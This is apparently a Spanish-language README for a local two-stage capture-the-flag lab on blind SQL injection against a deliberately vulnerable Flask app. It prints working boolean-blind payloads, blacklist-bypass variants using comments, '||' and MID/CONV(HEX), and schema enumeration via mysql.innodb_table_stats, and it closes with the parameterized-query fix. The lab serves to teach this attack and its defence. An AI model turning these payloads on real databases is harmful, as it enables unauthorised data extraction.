# Blind SQL Injection: laboratorio progresivo

Reproduce, en dos etapas, el reto de SQL injection ciega con evasión de filtro
del walkthrough `docs/ctf2.pdf`. La idea es construir la dificultad por partes:
primero se aprende el patrón de la inyección ciega y luego se añade el filtro
que hay que evadir.

| Etapa | Qué se añade | Filtro | Tabla del flag | Puerto |
|-------|--------------|--------|----------------|--------|
| **A** | Inyección ciega booleana | NO | conocida (`secret`) | `127.0.0.1:8010` |
| **B** | Lista negra + descubrimiento del esquema | SÍ | oculta, hay que enumerarla | `127.0.0.1:8011` |

Ambas etapas comparten la misma app (`app/`); el filtro se activa con la
variable de entorno `FILTER_ENABLED`, que fija cada `docker-compose.yml`.

## Estructura

```text
app/                 App Flask vulnerable (compartida) + Dockerfile
  app.py             El unico endpoint vulnerable es /read
stage-a/
  docker-compose.yml FILTER_ENABLED=0, publica en 127.0.0.1:8010
  db/init.sql        posts + tabla `secret` (nombre conocido)
  solve.py           Exploit de referencia (sin filtro)
stage-b/
  docker-compose.yml FILTER_ENABLED=1, publica en 127.0.0.1:8011
  db/init.sql        posts + señuelos + tabla del flag con nombre no adivinable
  solve.py           Exploit de referencia (con bypass del filtro)
```

## Requisitos

- **Docker** con el plugin `compose` v2 (`docker compose version`).
- Tu usuario en el grupo `docker`, para no anteponer `sudo` a cada comando:
  ```bash
  sudo usermod -aG docker $USER   # luego reabre la sesión...
  newgrp docker                   # ...o aplica el grupo solo en esta terminal
  ```
- **Python 3** con `requests` para los exploits de referencia (`pip install requests`).

Los servicios se publican solo en `127.0.0.1`, nunca en la red.

## Puesta en marcha

Cada etapa usa dos terminales: una mantiene los contenedores, la otra lanza el
exploit. Los ejemplos usan la etapa A; para la B cambia `stage-a` por `stage-b`
y el puerto `8010` por `8011`.

**Terminal 1 — levantar los contenedores:**

```bash
docker compose -f labs/sqli-blind/stage-a/docker-compose.yml up --build
```

La primera vez descarga las imágenes y construye la app (tarda unos minutos).
Está listo cuando en el log aparece:

```
Container sqli-blind-a-db-1  Healthy
web-1  |  * Running on http://0.0.0.0:5000
```

> ⚠️ **Entra por el puerto del host, no por el `5000`.** Ese `5000` que imprime
> Flask es el puerto *dentro* del contenedor. Desde el navegador se accede por el
> puerto que cada etapa publica en el host:
>
> | Etapa | URL en el navegador |
> |-------|---------------------|
> | A | <http://127.0.0.1:8010> |
> | B | <http://127.0.0.1:8011> |
>
> `http://127.0.0.1:5000` **no** funciona: en el host no hay nada escuchando ahí.

**Terminal 2 — el exploit de referencia** (cuando el `web` ya responde):

```bash
python3 labs/sqli-blind/stage-a/solve.py
```

Cada `solve.py` apunta por defecto a su puerto (`8010` / `8011`); también acepta
la URL como argumento: `python3 .../solve.py http://127.0.0.1:8010`.

**Terminal 3 (opcional) — ver las peticiones en vivo:**

```bash
docker compose -f labs/sqli-blind/stage-a/docker-compose.yml logs -f web
```

**Detener y limpiar** la etapa (borra también el volumen de la base de datos):

```bash
docker compose -f labs/sqli-blind/stage-a/docker-compose.yml down -v
```

### Problemas frecuentes

- **`permission denied ... /var/run/docker.sock`**: esa terminal no tiene el
  grupo `docker`. Ejecuta `newgrp docker` en ella, o reabre la sesión del usuario.
- **El build falla en `pip install` con `Temporary failure in name resolution`**:
  el contenedor de build no resuelve DNS. Configúralo en el demonio y reinícialo:
  ```bash
  echo '{ "dns": ["8.8.8.8", "1.1.1.1"] }' | sudo tee /etc/docker/daemon.json
  sudo systemctl restart docker
  ```
- **El puerto 8010/8011 ya está ocupado**: cambia el lado del host en el mapeo
  `ports:` del `docker-compose.yml` de la etapa (p. ej. `127.0.0.1:8020:5000`) y
  pásale esa URL al `solve.py`.

---

## Etapa A — Inyección ciega sin filtro

Levanta la etapa A (ver [Puesta en marcha](#puesta-en-marcha)) y abre
**<http://127.0.0.1:8010>**. La página "Read from Board" pide un `Index`.

### El concepto

El endpoint `/read` construye la consulta concatenando el `idx` directo:

```sql
SELECT idx, title, content FROM posts WHERE idx=<lo que escribas>
```

La respuesta solo distingue dos estados — `{"message":"ok", ...}` si la consulta
devuelve filas, `{"message":"No Post"}` si no — y un error SQL se trata como "sin
filas". Ese único bit (hay filas / no hay) es el **oráculo** de una inyección
**ciega booleana**.

1. **Confirmar la inyección.** Con `idx = -1 OR 1=1`, la condición es verdadera
   para todas las filas → se listan todos los posts.
2. **Averiguar la longitud** del dato objetivo, probando `N = 0,1,2,…`:
   ```
   -1 OR (length((SELECT flag FROM secret))=N)
   ```
3. **Extraer carácter por carácter** comparando cada posición contra el rango
   ASCII (búsqueda binaria con `>`):
   ```
   -1 OR (ascii(substr((SELECT flag FROM secret),i,1))>M)
   ```

En esta etapa el nombre de la tabla (`secret`) es conocido: el objetivo es
interiorizar el patrón *oráculo booleano → longitud → carácter por carácter*.

### Solución de referencia

```bash
pip install requests
python3 labs/sqli-blind/stage-a/solve.py
```

---

## Etapa B — Evasión de un filtro de lista negra

Levanta la etapa B (ver [Puesta en marcha](#puesta-en-marcha)) y abre
**<http://127.0.0.1:8011>**. En el código fuente de la página (ver *view-source*)
hay dos pistas en el pie: `Hint: /filter?` y `What if the index isn't just a
number?`. El endpoint `/filter` revela el código del filtro.

### El concepto

Ahora el `idx` pasa por `_filter()`, una **lista negra por subcadena**. Si el
`idx` contiene cualquiera de estas cadenas (en minúsculas), se rechaza:

```
admin  or  and  where  limit  '  0x  "  (espacio)  %
substr  ascii  substring  replace  union  sleep  benchmark  if  case
```

Los payloads legibles de la etapa A quedan todos bloqueados (empezando por `OR`).
Hay que reescribir cada técnica con equivalentes que no estén en la lista:

| Necesitas | Bloqueado | Bypass |
|-----------|-----------|--------|
| separar tokens | espacio | `/**/` (comentario SQL) |
| OR lógico | `or` | `||` (en MySQL/MariaDB es OR) |
| `substr`/`ascii` | ambos | `MID(...)` + `CONV(HEX(...),16,10)` → compara números, sin comillas |
| comillas | `'` `"` | no se usan: todo se compara como número |
| listar tablas | `information_schema` contiene `or` | `mysql.innodb_table_stats` |

Precedencia: `idx=-1||length(...)=N` se evalúa como `(idx=-1) OR (length(...)=N)`,
porque `=` tiene mayor precedencia que `||`.

El reto tiene dos fases:

1. **Descubrir el esquema.** El nombre de la tabla del flag no es adivinable y
   hay tablas señuelo. Como `information_schema` está bloqueado, se enumeran los
   nombres con:
   ```
   -1||length((select/**/group_concat(table_name)/**/from/**/mysql.innodb_table_stats))=N
   -1||CONV(hex(mid((select/**/group_concat(table_name)/**/from/**/mysql.innodb_table_stats),i,1)),16,10)=C
   ```
2. **Extraer el flag** de la tabla encontrada, con la misma técnica:
   ```
   -1||length((select/**/flag/**/from/**/<tabla>))=N
   -1||CONV(hex(mid((select/**/flag/**/from/**/<tabla>),i,1)),16,10)=C
   ```

### Solución de referencia

```bash
python3 labs/sqli-blind/stage-b/solve.py
```

---

## Qué debe saber el alumno

- SQL básico y funciones de cadena: `LENGTH`, `MID`/`SUBSTR`, `ASCII`, `HEX`,
  `CONV`, `GROUP_CONCAT`.
- Inyección ciega booleana: inferir datos de respuestas sí/no, sin ver el dato.
- Operadores de MySQL/MariaDB: `||` como OR (en otros motores es concatenación).
- Comentarios SQL (`/**/`) como separador para evadir el bloqueo del espacio.
- Fuentes de metadatos alternativas a `information_schema`
  (`mysql.innodb_table_stats`).
- Lógica de evasión de listas negras: buscar sinónimos funcionales de cada token
  prohibido. Una lista negra casi nunca es completa.
- Automatización con Python `requests` y algoritmos de búsqueda
  (lineal/binaria) para la exfiltración.

## La corrección

El fallo está en una sola línea de `/read`: `idx` se concatena en la consulta.
La defensa no es ampliar la lista negra (siempre evadible), sino **parametrizar**
la consulta y forzar el tipo entero:

```python
cur.execute("SELECT idx, title, content FROM posts WHERE idx=%s", (int(idx),))
```
